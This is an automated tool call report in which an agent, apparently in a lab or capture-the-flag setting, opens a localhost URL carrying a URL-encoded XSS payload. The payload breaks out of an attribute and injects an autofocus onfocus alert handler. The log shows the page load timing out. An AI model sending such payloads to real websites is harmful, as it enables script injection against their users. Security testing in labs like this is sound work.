# Tool Call Report: use_browser

## Basic Info

- **Tool**: use_browser
- **Task**: 1-4
- **Identifier**: browser_open_payload_url
- **Call ID**: 3Klg0x1hH1dHoWdFczgLae7zK5W

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
headless: "yes"
op: open
session: ai-browser
timeout: 15
url: http://127.0.0.1:32834/page?name=%22%20autofocus%20onfocus%3Dalert(String.fromCharCode(88,83,83))%20x%3D%22
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] browser opened, session=ai-browser, headless=true
[error] failed to navigate to http://127.0.0.1:32834/page?name=%22%20autofocus%20onfocus%3Dalert(String.fromCharCode(88,83,83))%20x%3D%22: wait page load: context deadline exceeded
``````````

## STDERR

(empty)
